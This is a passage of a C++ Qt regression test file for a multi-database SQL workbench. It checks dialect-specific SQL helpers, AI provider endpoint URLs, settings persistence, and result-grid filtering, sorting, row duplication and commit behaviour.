        QVERIFY(quesail::isClickHouseBFloat16Type("Array(BFloat16)"));
        QVERIFY(quesail::buildClickHouseDeleteWhereDateTimeExpr("ts", "2026-04-12T08:30:00Z").contains("parseDateTimeBestEffort"));
        const auto chCfg = quesail::normalizeClickHouseConnectionConfig("https://ch.cloud.internal/", 0, true, true);
        QVERIFY(chCfg.useTls && chCfg.port == 8443 && chCfg.disableLz4Compression);

        const auto duck2 = quesail::detectDuckDbVersionCapabilities("v2.0.1");
        QVERIFY(duck2.isV2OrNewer && duck2.supportsVariantType && duck2.supportsDuckLake);
        QVERIFY(quesail::isDuckDbVariantType("VARIANT"));
        QVERIFY(quesail::buildDuckDbTableCreationFallbackSql("main", "events").contains("duckdb_tables()"));

        bool intOk = false;
        QCOMPARE(quesail::decodeLibSqlIntegerValue(QJsonValue(QStringLiteral("9007199254740995")), &intOk), 9007199254740995LL);
        QVERIFY(intOk);
        const auto libUri = quesail::parseLibSqlFileUri("file:/var/data/app.db?mode=rw");
        QVERIFY(libUri.valid && libUri.queryParams.value("mode") == QStringLiteral("rw"));
        QVERIFY(!quesail::buildSqliteCipherInitPragmas("sqlcipher-v4", 64000, 4096).isEmpty());

        QVERIFY(quesail::buildRedshiftTableCreateFallbackSql("public", "orders").contains("SHOW TABLE"));
        QVERIFY(quesail::validateRedshiftAuthOptions("iam", "", "wg-prod").contains("Region"));
        QVERIFY(quesail::hasBalancedSnowflakeForLoopBlocks("FOR r IN c DO RETURN 1; END FOR;"));
        QVERIFY(!quesail::buildHiveKerberosJdbcOptions("hive/_HOST@REALM", "REALM", "auth-conf").isEmpty());
        QCOMPARE(quesail::resolveDatabricksSafeCatalogName("", "hive_metastore"), QStringLiteral("hive_metastore"));
        QCOMPARE(quesail::detectInfluxDbMajorVersion("v2.7.5"), 2);
        QStringList fluxCols;
        const auto fluxRows = quesail::parseInfluxDb2FluxCsvTable(
            "#datatype,string,long,double\n,result,table,_value\n,,0,42.5\n", &fluxCols);
        QCOMPARE(fluxRows.size(), 1);
        QCOMPARE(fluxCols.last(), QStringLiteral("_value"));
    }

    // Group 2 & 3: SQL Server, Data Compare, Vitess/Batch Export, AI Gemini/DeepSeek, Connections/SSH/MasterPwd/Updater/Watchdog
    {
        QCOMPARE(quesail::formatSqlServerBitExportLiteral(true), QStringLiteral("1"));
        QVERIFY(quesail::buildSqlServerExplicitInsertSql("dbo", "users", {"id", "name"}, {"1", "'Alice'"}).contains("[id], [name]"));
        QVERIFY(quesail::buildCrossDialectDataCompareSelectSql(
                    quesail::DatabaseKind::SQLServer, "dbo", "users", {"id"}, {"name"})
                    .contains("ORDER BY [id]"));
        QVERIFY(quesail::buildVitessSafeTablesCatalogSql("commerce").contains("information_schema.TABLES"));
        QVERIFY(quesail::formatAccurateTableSizeAndRows(120, 100, 2048).contains("120 rows"));
        QCOMPARE(quesail::planChunkedCrossDbExportBatches(2500, 1000).totalBatches, 3);

        QCOMPARE(quesail::buildGeminiGenerateContentUrl("https://generativelanguage.googleapis.com", "gemini-2.5-flash"),
                 QStringLiteral("https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent"));
        const auto gemErr = quesail::parseGeminiApiError(
            "{\"error\":{\"status\":\"INVALID_ARGUMENT\",\"message\":\"bad model\"}}", 400);
        QVERIFY(gemErr.contains("INVALID_ARGUMENT"));
        QCOMPARE(quesail::buildDeepSeekChatEndpointUrl("https://api.deepseek.com"),
                 QStringLiteral("https://api.deepseek.com/chat/completions"));
        const auto dsDraft = quesail::normalizeCustomAiProfileForEdit(
            QJsonObject{{"name", "DS"}, {"provider", "deepseek"}, {"baseUrl", "https://api.deepseek.com"}, {"model", "deepseek-chat"}});
        QVERIFY(dsDraft.valid && dsDraft.model == QStringLiteral("deepseek-chat"));

        const QString redUrl = quesail::formatCopyableRedactedConnectionUrl(
            quesail::DatabaseKind::PostgreSQL, "db.internal", 5432, "prod", "appuser");
        QCOMPARE(redUrl, QStringLiteral("postgres://appuser@db.internal:5432/prod"));
        QVERIFY(!quesail::formatMissingDriverLibraryHint(quesail::DatabaseKind::Oracle).isEmpty());
        QVERIFY(quesail::verifyMasterPasswordRotation(true, "NewStrongPass!1", "NewStrongPass!1"));
        QCOMPARE(quesail::selectPlatformSecretBackend("linux", true), QStringLiteral("linux-secret-service"));
        QVERIFY(quesail::formatManualUpdateCheckStatus(true, true, "0.61.0", "").contains("0.61.0"));
        QVERIFY(quesail::shouldPresentUpdateNoticeNonModally(true));
        QVERIFY(quesail::evaluateOperationWatchdogTimeout("Query", 120, 60).shouldAutoCancel);
    }

    // Group 4: Grid, Editor, Quick Search, ER, Theme Contrast & 6 Settings Round-Trip
    {
        QCOMPARE(quesail::findEmptyOrNullColumnIndices({{"a", "", QVariant()}}, 3, true),
                 QVector<int>({1, 2}));
        QVERIFY(quesail::isRightAlignedNumericColumnType("DECIMAL(12,2)"));
        QCOMPARE(quesail::computeResultRowDisplayNumber(0, 200), 201);
        QVERIFY(!quesail::formatLocalizedDecimalNumber(1234.5, 2, "pt_BR").isEmpty());
        QCOMPARE(quesail::formatCopiedColumnNames({"id", "email"}, ", ", true),
                 QStringLiteral("\"id\", \"email\""));
        QCOMPARE(quesail::formatRowsWithCustomRowDelimiter({{"1", "a"}, {"2", "b"}}, "|", ","),
                 QStringLiteral("1|a,2|b"));
        QCOMPARE(quesail::extractSelectedSqlStatementsInclusive("SELECT 1;\nSELECT 2", 10, 18),
                 QStringLiteral("SELECT 2"));
        QCOMPARE(quesail::selectSqlWordIncludingTempPrefix("SELECT * FROM #tmp_orders;", 16),
                 QStringLiteral("#tmp_orders"));
        QVERIFY(quesail::buildSqlOpenDialogFilters(true).contains(QStringLiteral("所有文件 (*)")));

        QHash<QString, QString> keys = {{"editor.run", "Ctrl+Enter"}};
        QVERIFY(quesail::unbindActionShortcut(keys, "editor.run") && !keys.contains("editor.run"));
        QVERIFY(quesail::shouldAllowGlobalShortcutInMode("Ctrl+P", true, true));

        const auto hits = quesail::searchObjectsAcrossSchemasFuzzy(
            {{"public", "orders", "TABLE"}, {"sales", "order_items", "TABLE"}, {"sales", "sp_calc", "PROCEDURE"}},
            "order", true, 10);
        QCOMPARE(hits.size(), 2);
        QSet<QString> expanded{"c1/db1"};
        QVERIFY(!quesail::toggleNavigatorBranchExpanded(expanded, "c1/db1"));
        const auto sortedMeta = quesail::sortMetadataPanelRows({{"z_col", "int"}, {"a_col", "text"}}, 0, true);
        QCOMPARE(sortedMeta.first().first(), QStringLiteral("a_col"));
        QVERIFY(quesail::computeDragAutoscrollDeltaPx(5, 400, 28) < 0);
        QCOMPARE(quesail::filterDatabaseSwitcherItems({"analytics", "app_db"}, "db", "app_db"),
                 QStringList({QStringLiteral("app_db")}));

        QStringList erWarn;
        QVERIFY(quesail::er::validateErDiagramBuildInputs({"orders", "users"}, {{"orders", "missing_tbl"}}, &erWarn));
        QCOMPARE(erWarn.size(), 1);
        QCOMPARE(quesail::resolveEffectiveEditorThemeMode("dark", true), QStringLiteral("dark"));
        QVERIFY(quesail::verifyThemeContrastAccessibility(QColor(0, 0, 0), QColor(255, 255, 255), 4.5));
        QVERIFY(quesail::shouldPipeFormatterPayloadViaStdin(8192, 4096));

        QCOMPARE(quesail::ui::preparePastedCellValue("  hello  ", false), QStringLiteral("  hello  "));
        QCOMPARE(quesail::ui::resolveResultColumnThemeRole(true, false, "int"), QStringLiteral("foreignKey"));
        QVERIFY(quesail::ui::shouldClearCellSelectionOverlayAfterEditorClose(true, true));
        QCOMPARE(quesail::ui::resolvePaginatedTableOpenLimit(250), 250);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        ApplicationSettings s;
        s.sqlEditorWordWrap = true;
        s.autoTriggerAutocomplete = false;
        s.insertSpaceAfterCompletion = true;
        s.trimPastedCellWhitespace = true;
        s.keepQuickLookWindowOnAppSwitch = true;
        s.showResultRowNumbers = false;
        saveApplicationSettings(dir.filePath("bw.json"), s);
        const auto r = loadApplicationSettings(dir.filePath("bw.json"));
        QVERIFY(r.sqlEditorWordWrap && !r.autoTriggerAutocomplete && r.insertSpaceAfterCompletion &&
                r.trimPastedCellWhitespace && r.keepQuickLookWindowOnAppSwitch && !r.showResultRowNumbers);
        QVERIFY(resolveDefaultMainWindowSize(QRect(0, 0, 1920, 1080)).width() >= 1024);
    }
}

void WorkbenchRegressionTest::testSprintBWBugFixesAndRegressions() {
    // ClickHouse Safe Catalog & Version, DuckDB Cancel, SQLite Paths/Quotes/Recreated, SQL Server FK/FastCatalog/CTE/TLS
    {
        QCOMPARE(quesail::parseClickHouseServerVersionLoose("ClickHouse 0.8.5"), QStringLiteral("0.8.5"));
        QCOMPARE(quesail::formatClickHouseSpecialColumnPlaceholder("AggregateFunction(uniq, UInt64)", QByteArray(8, '\x01')),
                 QStringLiteral("<AggregateFunction(uniq, UInt64): 8 bytes>"));
        QVERIFY(quesail::buildClickHouseSafeTablesCatalogSql("default").contains("is_temporary = 0"));
        QVERIFY(quesail::shouldIssueDuckDbInterrupt(false, 5000, 3000));

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QVERIFY(!quesail::validateSqliteDatabasePath(dir.filePath("missing_file.db"), false).valid);
        QVERIFY(quesail::validateSqliteDatabasePath(dir.filePath(".hidden_dir/empty_new.db"), true).valid);
        QVERIFY(quesail::didSqliteFileGetRecreated(100, 1000, 50, 2000, true, true));

        const auto stmts = quesail::splitSqliteStatementsPreservingEscapedQuotes(
            "INSERT INTO notes VALUES ('it''s fine; keep'); SELECT 2;");
        QCOMPARE(stmts.size(), 2);
        const auto inlineFks = quesail::parseSqliteShorthandForeignKeys(
            "CREATE TABLE items (id INTEGER PRIMARY KEY, order_id INTEGER REFERENCES orders(id));");
        QCOMPARE(inlineFks.size(), 1);
        QCOMPARE(inlineFks.first().referencedTable, QStringLiteral("orders"));

        QCOMPARE(quesail::buildSqlServerDropForeignKeySql("dbo", "items", "FK_items_orders"),
                 QStringLiteral("ALTER TABLE [dbo].[items] DROP CONSTRAINT [FK_items_orders];"));
        QCOMPARE(quesail::mapSqlServerTypeToMySql("NVARCHAR(MAX)"), QStringLiteral("LONGTEXT"));
        QVERIFY(quesail::applyHiveSparkFetchLimitSql("SELECT * FROM events", 200).contains("LIMIT 200"));
        QVERIFY(!quesail::buildSqlServerFastCatalogTablesSql("dbo", false).contains("extended_properties"));
        QCOMPARE(quesail::ensureSqlServerCteLeadingSemicolon("WITH c AS (SELECT 1) SELECT * FROM c"),
                 QStringLiteral(";WITH c AS (SELECT 1) SELECT * FROM c"));
        QVERIFY(quesail::isSqlServerDisconnectError("Communication link failure"));
        QVERIFY(quesail::diagnoseSqlServerTlsOrNtlmError("The login is from an untrusted domain").contains("NTLM"));
        QVERIFY(!quesail::buildSqlServerNtlmAuthProperties("CORP", true).isEmpty());
    }

    // Fast Execute / Restore / Row Mutation / Cancel / Connection Resume / SSH Negotiation / Passfile / Script Save
    {
        QVERIFY(quesail::shouldSkipSlowResultMetadataLookup(quesail::DatabaseKind::MySQL, 8, true));
        QVERIFY(quesail::diagnoseMySqlRestoreExitCode(12, "packet too large").contains("12"));
        QString err;
        QVERIFY(!quesail::validateCrossDialectBackupOptions(quesail::DatabaseKind::MySQL, "sql", false, false, &err));
        QVERIFY(!quesail::validateSingleRowMutationSafety({}, {}, 1, &err));
        QVERIFY(quesail::isQueryInterruptedByUserError(quesail::DatabaseKind::MySQL, "ERROR 1317 (70100): Query execution was interrupted"));
        QCOMPARE(quesail::deriveResultTabTitleFromStatement("SELECT * FROM HR.EMPLOYEES WHERE ID = 1", 1),
                 QStringLiteral("EMPLOYEES"));

        QVERIFY(!quesail::evaluateConnectionHealthAfterResume(10, true, 300));
        QVERIFY(quesail::canForceCloseUnreachableConnection(true, false, 2000));
        QVERIFY(quesail::diagnoseMalformedPacketError(quesail::DatabaseKind::MySQL, "Malformed packet").contains("MySQL"));
        QVERIFY(!quesail::validatePreConnectCommandHook("   ", &err));
        QVERIFY(quesail::diagnoseAlgorithmNegotiationFailure("Algorithm negotiation fail").contains("SSH"));
        QCOMPARE(quesail::resolveSshTunnelTargetHostPort(quesail::DatabaseKind::SQLServer, "10.0.0.8", 0).second, 1433);
        QVERIFY(!quesail::resolveSharedServerPassfilePolicy(true, false, true));

        QVERIFY(quesail::requiresSavePromptOnClose(false, "SELECT 1;", true));
        QVERIFY(!quesail::validateSavedScriptFileReference("/nonexistent/missing_script.sql", &err));
        QVERIFY(!quesail::validateExternalEditorCommand("", &err));
    }
}

void WorkbenchRegressionTest::testQueryResultViewingAndEditingParity() {
    using namespace quesail;
    using Op = ResultModel::FilterOperator;

    // 1. ResultModel: numeric range filtering (<, <=, >, >=), multi-condition AND/OR, multi-column sort.
    {
        ResultModel model;
        QueryResult res;
        res.columns = {"id", "name", "score"};
        res.columnTypes = {"INTEGER", "TEXT", "DOUBLE"};
        res.rows = {
            {1, QStringLiteral("alpha"), 10.5},
            {2, QStringLiteral("beta"), 25.0},
            {10, QStringLiteral("gamma"), 5.5},
            {QVariant{}, QStringLiteral("delta"), QVariant{}}
        };
        model.setResult(res);

        model.setFilter(ResultModel::Filter{0, Op::Greater, QStringLiteral("2")});
        QCOMPARE(model.rowCount(), 1);
        QCOMPARE(model.index(0, 0).data(Qt::UserRole).toInt(), 10);

        model.setFilter(ResultModel::Filter{2, Op::AtLeast, QStringLiteral("10.5")});
        QCOMPARE(model.rowCount(), 2);

        model.setFilters({
            {0, Op::Greater, QStringLiteral("1")},
            {2, Op::Less, QStringLiteral("20")}
        }, false);
        QCOMPARE(model.rowCount(), 1);
        QCOMPARE(model.index(0, 1).data(Qt::UserRole).toString(), QStringLiteral("gamma"));

        model.setFilters({
            {0, Op::Equals, QStringLiteral("1")},
            {0, Op::IsNull, {}}
        }, true);
        QCOMPARE(model.rowCount(), 2);

        model.setFilters({});
        model.setSortColumns({{2, Qt::DescendingOrder}, {0, Qt::AscendingOrder}});
        QCOMPARE(model.index(0, 1).data(Qt::UserRole).toString(), QStringLiteral("beta"));
        QCOMPARE(model.index(3, 1).data(Qt::UserRole).toString(), QStringLiteral("delta"));
    }

    // 2. QueryPane inline filter/sort bar + multi-condition filter dialog + language switch.
    {
        QueryPane pane({}, WorkspaceTabKind::Query);
        pane.resize(1100, 700);
        pane.show();

        auto* bar = pane.findChild<QWidget*>("queryResultFilterBar");
        auto* filterCol = pane.findChild<QComboBox*>("queryResultInlineFilterColumn");
        auto* filterOp = pane.findChild<QComboBox*>("queryResultInlineFilterOp");
        auto* filterVal = pane.findChild<QLineEdit*>("queryResultInlineFilterValue");
        auto* applyBtn = pane.findChild<QToolButton*>("applyQueryResultInlineFilter");
        auto* clearBtn = pane.findChild<QToolButton*>("clearQueryResultInlineFilter");
        auto* sortCol = pane.findChild<QComboBox*>("queryResultInlineSortColumn");
        auto* sortDir = pane.findChild<QComboBox*>("queryResultInlineSortDirection");
        auto* advBtn = pane.findChild<QToolButton*>("queryResultAdvancedCriteria");
        QVERIFY(bar && filterCol && filterOp && filterVal && applyBtn && clearBtn && sortCol && sortDir && advBtn);
        QVERIFY(bar->isHidden());

        QueryResult res;
        res.columns = {"id", "label", "amount"};
        res.columnTypes = {"INTEGER", "TEXT", "DOUBLE"};
        res.rows = {
            {1, QStringLiteral("one"), 15.0},
            {2, QStringLiteral("two"), 40.0},
            {10, QStringLiteral("ten"), 8.0}
        };
        pane.model->setResult(res);
        QVERIFY(bar->isVisible());
        QCOMPARE(filterCol->count(), 4);

        filterCol->setCurrentIndex(filterCol->findData(0));
        filterOp->setCurrentIndex(filterOp->findData(int(DataFilter::Greater)));
        filterVal->setText(QStringLiteral("2"));
        applyBtn->click();
        QCOMPARE(pane.model->rowCount(), 1);
        QCOMPARE(pane.model->index(0, 1).data(Qt::UserRole).toString(), QStringLiteral("ten"));

        clearBtn->click();
        QCOMPARE(pane.model->rowCount(), 3);

        sortCol->setCurrentIndex(sortCol->findData(2));
        sortDir->setCurrentIndex(1);
        emit sortCol->activated(sortCol->currentIndex());
        QCOMPARE(pane.model->index(0, 0).data(Qt::UserRole).toInt(), 2);

        // Multi-condition OR via filter dialog.
        bool dialogVerified = false;
        QTimer::singleShot(0, &pane, [&] {
            auto* dialog = pane.findChild<QDialog*>("queryResultFilterDialog");
            if (!dialog) return;
            auto* c0 = dialog->findChild<QComboBox*>("queryResultFilterColumn");
            auto* o0 = dialog->findChild<QComboBox*>("queryResultFilterOperator");
            auto* v0 = dialog->findChild<QLineEdit*>("queryResultFilterValue");
            auto* addCond = dialog->findChild<QToolButton*>("addQueryResultCondition");
            auto* matchCombo = dialog->findChild<QComboBox*>("queryResultFilterMatch");
            auto* okBtn = dialog->findChild<QPushButton*>("applyQueryResultFilter");
            if (!c0 || !o0 || !v0 || !addCond || !matchCombo || !okBtn) {
                dialog->reject();
                return;
            }
            c0->setCurrentIndex(0);
            o0->setCurrentIndex(o0->findData(int(Op::Equals)));
            v0->setText(QStringLiteral("1"));
            addCond->click();
            auto extraCols = dialog->findChildren<QComboBox*>("queryResultFilterColumnExtra");
            auto extraOps = dialog->findChildren<QComboBox*>("queryResultFilterOperatorExtra");
            auto extraVals = dialog->findChildren<QLineEdit*>("queryResultFilterValueExtra");
            if (extraCols.size() == 1 && extraOps.size() == 1 && extraVals.size() == 1) {
                extraCols.first()->setCurrentIndex(0);
                extraOps.first()->setCurrentIndex(extraOps.first()->findData(int(Op::Greater)));
                extraVals.first()->setText(QStringLiteral("5"));
                matchCombo->setCurrentIndex(1); // OR
                dialogVerified = true;
                okBtn->click();
            } else {
                dialog->reject();
            }
        });
        advBtn->click();
        QVERIFY(dialogVerified);
        QCOMPARE(pane.model->rowCount(), 2);

        // Language switch retranslates inline sort defaults cleanly.
        const auto savedLang = quesail::currentUiLanguage();
        quesail::ui::installUiAutoTranslator(qApp);
        quesail::setCurrentUiLanguage(quesail::UiLanguage::EnUs);
        QEvent langEv(QEvent::LanguageChange);
        QApplication::sendEvent(&pane, &langEv);
        QApplication::sendPostedEvents();
        QVERIFY(!sortCol->itemText(0).contains(QStringLiteral("默认")));
        quesail::setCurrentUiLanguage(savedLang);
        QApplication::sendEvent(&pane, &langEv);
        QApplication::sendPostedEvents();
    }

    // 3. DataGridModel: duplicateRows, theme-safe backgrounds, search highlight, commit result patch.
    {
        TableDefinition schema;
        schema.node.object = QStringLiteral("orders");
        TableColumn idCol;
        idCol.name = QStringLiteral("id");
        idCol.type = QStringLiteral("INTEGER");
        idCol.primaryKey = 1;
        idCol.autoIncrement = true;
        TableColumn nameCol;
        nameCol.name = QStringLiteral("title");
        nameCol.type = QStringLiteral("TEXT");
        TableColumn genCol;
        genCol.name = QStringLiteral("computed");
        genCol.type = QStringLiteral("TEXT");
        genCol.generatedExpression = QStringLiteral("upper(title)");
        schema.columns = {idCol, nameCol, genCol};

        DataPageResult page;
        page.schema = schema;
        page.editable = true;
        page.result.columns = {"id", "title", "computed"};
        page.result.rows = {
            {1, QStringLiteral("alpha"), QStringLiteral("ALPHA")},
            {2, QStringLiteral("beta"), QStringLiteral("BETA")}
        };

        DataGridModel dm;
        dm.setPage(page);
        QCOMPARE(dm.duplicateRows({0}), 1);
        QCOMPARE(dm.rowCount(), 3);
        QCOMPARE(dm.rows.at(2).state, DataRowState::Inserted);
        QCOMPARE(dm.index(2, 0).data(Qt::DisplayRole).toString(), QStringLiteral("DEFAULT"));
        QCOMPARE(dm.index(2, 1).data(Qt::EditRole).toString(), QStringLiteral("alpha"));
        QCOMPARE(dm.index(2, 2).data(Qt::DisplayRole).toString(), QStringLiteral("DEFAULT"));

        const QString savedTheme = quesail::currentThemeId();
        quesail::setCurrentThemeId(QStringLiteral("light"));
        const QColor lightInserted = dm.index(2, 1).data(Qt::BackgroundRole).value<QColor>();
        quesail::setCurrentThemeId(QStringLiteral("dark"));
        const QColor darkInserted = dm.index(2, 1).data(Qt::BackgroundRole).value<QColor>();
        quesail::setCurrentThemeId(savedTheme);
        QVERIFY(lightInserted.isValid() && darkInserted.isValid() && lightInserted != darkInserted);

        dm.setSearchHighlight(QStringLiteral("beta"));
        QCOMPARE(dm.searchMatches().size(), 2); // title="beta" + computed="BETA" (case-insensitive)
        QCOMPARE(dm.currentSearchMatchIndex(), 0);
        QVERIFY(dm.navigateSearchMatch(1).has_value());
        QCOMPARE(dm.currentSearchMatchIndex(), 1);

        QVERIFY(dm.setData(dm.index(0, 1), QStringLiteral("alpha-v2")));
        QVERIFY(dm.setData(dm.index(2, 0), 99));
        dm.deleteRows({1});
        QueryResult base = page.result;
        dm.applyCommittedChangesToResult(base, {0, 1});
        QCOMPARE(base.rows.size(), 2);
        QCOMPARE(base.rows.at(0).at(1).toString(), QStringLiteral("alpha-v2"));
        QCOMPARE(base.rows.at(1).at(0).toInt(), 99);
    }

    // 4. CachedQueryRowsEditor + QueryPane parity: duplicate, paste, editable viewCell,
    // search highlight in edit mode, inspector drawer types/comments, and committed patch.
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        ConnectionProfile profile;
        profile.id = QStringLiteral("sqlite-parity");
        profile.name = QStringLiteral("Parity SQLite");
        profile.driver = DatabaseKind::SQLite;
        profile.database = quesail::test::sqliteFixture(dir.path());

        auto db = connectDatabase(profile);
        const auto cancel = cancellation();
        QVERIFY(db->execute("CREATE TABLE items (id INTEGER PRIMARY KEY AUTOINCREMENT, title TEXT NOT NULL, note TEXT)", {}, cancel).error.isEmpty());
        QVERIFY(db->execute("INSERT INTO items (id, title, note) VALUES (1, 'first', 'memo-1'), (2, 'second', NULL)", {}, cancel).error.isEmpty());
        const auto rawRes = db->execute("SELECT * FROM items;", {}, cancel);
        QVERIFY(rawRes.error.isEmpty());
        const auto resolvedDs = queryDataSource(*db, profile, QStringLiteral("SELECT * FROM items;"), cancel, &rawRes);
        QVERIFY(resolvedDs && resolvedDs->editableSnapshot);
        db.reset();

        QueryService service;
        QueryPane pane({profile}, WorkspaceTabKind::Query);
        pane.profileId = profile.id;
        pane.database = profile.database;
        pane.resize(1200, 800);
        pane.show();

        QueryOutcome outcome;
        outcome.results << rawRes;
        outcome.result = rawRes;
        outcome.dataSource = resolvedDs;
        pane.applyOutcome(outcome, QStringLiteral("2 行"), &profile, {});

        auto resolve = [profile] { return std::optional<ConnectionProfile>(profile); };
        pane.editResultRows(service, profile, *resolvedDs->editableSnapshot, resolve, false);
        QVERIFY(pane.editingResultRows());

        auto* editor = pane.findChild<CachedQueryRowsEditor*>("queryResultEditor");
        QVERIFY(editor);
        auto* dupBtn = editor->findChild<QToolButton*>("duplicateCachedQueryRow");
        auto* pasteBtn = editor->findChild<QToolButton*>("pasteCachedQueryRows");
        auto* cellBtn = editor->findChild<QToolButton*>("viewCachedQueryCell");
        auto* refreshBtn = editor->findChild<QToolButton*>("refreshCachedQueryRows");
        auto* openSourceBtn = editor->findChild<QToolButton*>("openCachedQuerySourceTable");
        auto* commitBtn = editor->findChild<QToolButton*>("commitCachedQueryRows");
        QVERIFY(dupBtn && pasteBtn && cellBtn && refreshBtn && openSourceBtn && commitBtn);

        QSignalSpy openSourceSpy(&pane, &QueryPane::openSourceDataPaneRequested);
        openSourceBtn->click();
        QCOMPARE(openSourceSpy.size(), 1);

        // Inspector drawer works during edit mode with column types and comments.
        auto* inspectorBtn = pane.findChild<QToolButton*>("queryResultInspector");
        QVERIFY(inspectorBtn);
        inspectorBtn->click();
        auto* drawer = pane.findChild<quesail::ui::CellInspectorDrawer*>("cellInspectorDrawer");
        QVERIFY(drawer && drawer->isVisible());
        pane.table->setCurrentIndex(editor->model()->index(0, 1));
        QApplication::processEvents();

        // Search highlight works in edit mode.
        auto* locateBtn = pane.findChild<QToolButton*>("queryResultLocateSearch");
        auto* searchInput = pane.findChild<QLineEdit*>("queryResultSearchInput");
        auto* searchCount = pane.findChild<QLabel*>("queryResultSearchCount");
        QVERIFY(locateBtn && searchInput && searchCount && locateBtn->isEnabled());
        locateBtn->setChecked(true);
        searchInput->setText(QStringLiteral("memo-1"));
        QCOMPARE(searchCount->text(), QStringLiteral("1 / 1"));
        locateBtn->setChecked(false);

        // Editable cell dialog writes back to DataGridModel.
        pane.table->setCurrentIndex(editor->model()->index(0, 1));
        bool cellEdited = false;
        QTimer::singleShot(0, &pane, [&] {
            auto* dlg = pane.findChild<QDialog*>("resultCellDialog");
            if (!dlg) return;
            auto* txt = dlg->findChild<QPlainTextEdit*>("resultCellText");
            auto* applyCell = dlg->findChild<QPushButton*>("resultCellApply");
            if (txt && !txt->isReadOnly() && applyCell) {
                txt->setPlainText(QStringLiteral("first-via-dialog"));
                cellEdited = true;
                applyCell->click();
            } else {
                dlg->reject();
            }
        });
        cellBtn->click();
        QVERIFY(cellEdited);
        QCOMPARE(editor->model()->index(0, 1).data(Qt::EditRole).toString(), QStringLiteral("first-via-dialog"));

        // Duplicate row copies values into a staged new row, then commit updates pane->model.
        dupBtn->click();
        QCOMPARE(editor->model()->rowCount(), 3);
        QCOMPARE(editor->model()->index(2, 1).data(Qt::EditRole).toString(), QStringLiteral("first-via-dialog"));
        QVERIFY(editor->model()->setData(editor->model()->index(2, 0), 3));

        QSignalSpy commitSpy(&service, &QueryService::dataCommitCompleted);
        commitBtn->click();
        QTRY_COMPARE_WITH_TIMEOUT(commitSpy.size(), 1, 5000);
        QVERIFY2(qvariant_cast<DataCommitResult>(commitSpy.first().at(1)).error.isEmpty(),
                 qPrintable(qvariant_cast<DataCommitResult>(commitSpy.first().at(1)).error));
        QTRY_COMPARE(editor->model()->pendingCount(), 0);
        QVERIFY(pane.editingResultRows());
        QCOMPARE(pane.model->rowCount(), 3);
        QCOMPARE(pane.model->index(0, 1).data(Qt::UserRole).toString(), QStringLiteral("first-via-dialog"));
        QCOMPARE(pane.model->index(2, 0).data(Qt::UserRole).toInt(), 3);

        // Editor stays attached and ready for consecutive edits and commits.
        QVERIFY(editor->model()->setData(editor->model()->index(2, 1), QStringLiteral("third-continued")));
        commitBtn->click();
        QTRY_COMPARE_WITH_TIMEOUT(commitSpy.size(), 2, 5000);
        QVERIFY2(qvariant_cast<DataCommitResult>(commitSpy.at(1).at(1)).error.isEmpty(),
                 qPrintable(qvariant_cast<DataCommitResult>(commitSpy.at(1).at(1)).error));
        QTRY_COMPARE(editor->model()->pendingCount(), 0);
        QVERIFY(pane.editingResultRows());
        QCOMPARE(pane.model->index(2, 1).data(Qt::UserRole).toString(), QStringLiteral("third-continued"));
    }
}

QTEST_MAIN(WorkbenchRegressionTest)
#include "workbench_regression_test.moc"
